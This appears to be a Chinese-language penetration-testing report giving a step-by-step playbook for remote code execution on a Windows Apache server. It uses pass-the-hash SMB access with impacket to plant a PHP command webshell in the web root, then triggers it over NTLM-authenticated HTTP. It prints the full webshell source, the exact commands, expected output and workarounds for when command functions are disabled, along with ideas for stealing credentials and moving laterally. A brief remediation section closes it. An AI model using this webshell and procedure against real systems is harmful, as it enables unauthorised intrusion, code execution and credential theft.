# Windows Apache 站点：SMB 管理共享写 PHP 马 → NTLM 认证后 RCE

## 概述

目标是一台 Windows 上的 Apache(mod_php) 站点。攻击者持有对该主机 **C$/ADMIN$ 有管理权限** 的账号（域管或本地管理员 RID500）的 NT 哈希，通过 impacket `smbclient.py` 做 PtH，把 PHP 命令马直接 `put` 到 Apache 的 DocumentRoot。站点启用 `mod_authn_ntlm` 时，只需任一有效域账号（不需要业务授权、不需要管理员）即可访问该马，命令以 **Apache 服务账号** 身份执行。

适用面：任何 Windows + Apache 站点，只要 445 可写且 DocumentRoot 在可写共享所在的卷上。不依赖业务代码漏洞，确定性高。

## 前置条件

1. 一个对目标 C$/ADMIN$ 有管理权限账号的 **NT 哈希**（RID500 本地管理员或域管组成员）。
2. 到目标 TCP/445 可达（直连、SOCKS5、或本地端口转发均可）。
3. 目标为 Windows + Apache `mod_php`（非 FastCGI 也可）。
4. 若站点启用 `mod_authn_ntlm`：额外需要一个有效域账号口令（普通账号即可）。
5. DocumentRoot 位于系统盘（典型 `C:\Apache24-interfaces\htdocs`），以便从 `C$` 写入。

## 复现步骤

### 0) 确认 445 与共享

```bash
# 经隧道/转发把内网 445 映射到本地 127.0.0.x:445 亦可
printf 'shares\nexit\n' | smbclient.py -hashes ':<NT_HASH>' -no-pass \
    -target-ip <APP_HOST> '<DOMAIN>/<admin_user>@<APP_HOST>'
```

判据：输出含

```
ADMIN$   Disk  Remote Admin
C$       Disk  Default share
IPC$     IPC   Remote IPC
```

若只有 IPC$ 或报 `STATUS_LOGON_FAILURE`，该哈希在此主机无管理权限 —— 换账号，不要继续。

### 1) 定位站点根

```bash
# 同一个 smbclient 会话里
use C$
cd Apache24-interfaces\conf
get httpd.conf
```

确认三行：

```
Listen 8090
DocumentRoot "C:/Apache24-interfaces/htdocs"
<Directory ...>  NTLMAuth On / Require valid-user
```

若 DocumentRoot 不在 C: 盘，改用对应盘符的共享（D$/E$…）。

### 2) 写入 PHP 命令马

```bash
cat > zzcmd.php <<'EOF'
<?php $c=$_POST['c']?:$_GET['c']; echo "[HOST] ".gethostname()."\n"; echo "[OUT] "; system($c); ?>
EOF

printf 'use C$\ncd Apache24-interfaces\\htdocs\nput zzcmd.php\nls\nexit\n' | \
  smbclient.py -hashes ':<NT_HASH>' -no-pass \
  -target-ip <APP_HOST> '<DOMAIN>/<admin_user>@<APP_HOST>'
```

判据：`ls` 能看到 `zzcmd.php` 及字节数（约 100–300B，时间戳为当前）。
失败：`STATUS_ACCESS_DENIED` / `STATUS_OBJECT_NAME_NOT_FOUND`（路径或盘符错）。

可选旁证：写一个 `zzprobe.txt` 后用 HTTP GET 取回内容，证明该目录就是 Web 对外目录。

### 3) 经 HTTP 触发命令

```bash
curl -sS -i --ntlm -u '<DOMAIN>\<any_valid_user>:<PASS>' \
  -d 'c=whoami' http://<APP_HOST>:8090/zzcmd.php
```

判据（必须同时成立）：

```
HTTP/1.1 200 OK
[HOST] <hostname>
[OUT] <domain>\<apache_svc_account>
```

`<hostname>` 与目标主机名一致、`[OUT]` 是 Apache 服务账号（非匿名、非 SYSTEM）即为该站点的真实代码执行。再补一发 `-d 'c=hostname'` 与 `-d 'c=ipconfig'`。

## 失败排查（常见原因）

| 现象 | 原因 |
|---|---|
| 401 + `WWW-Authenticate: NTLM` | 域账号/口令错；mod_authn_ntlm 已生效，换有效账号即可 |
| 401 + 无 NTLM 挑战 | vhost 未启用 NTLMAuth / 模块未加载 / 访问了错误端口 |
| 200 但返回 PHP 源码原文 | 文件不在 DocumentRoot，或该目录未用 mod_php 处理 |
| 404 | DocumentRoot 路径判断错误，回 httpd.conf 复核 |
| `put` 报 ACCESS_DENIED | 哈希对应账号在本机不是管理员（只对其它主机有效） |
| 命令无回显 / 空白 | `disable_functions` 含 system；改用 `shell_exec`、`proc_open` 或文件写+读回 |

## 影响与后续

- 可读站点配置（如 `conexion.php`/`globales.php`）取数据库、SFTP 生产凭据。
- 该主机可作为内网横向据点（访问同段其它应用/文件/MSSQL 主机）。
- 以 Apache 服务账号身份，通常可读站点目录全部代码与配置。

## 修复建议

- 轮换被泄露的账号凭据，撤销其跨主机本地管理员权限（最小权限，管理共享做 ACL 限制）。
- 清理 Web 根下非业务文件；对 DocumentRoot 实施文件完整性监控 / 防篡改。
- 站点在 NTLM 之上增加应用级授权与最小权限运行账号。
- 限制 445/管理端口的来源网段；凭据迁入密钥库，禁止硬编码。

## 脱敏说明

原环境中的域名、账号、NT 哈希、口令已替换为 `<DOMAIN>` / `<admin_user>` / `<NT_HASH>` / `<PASS>`；复现时按本环境实际值替换。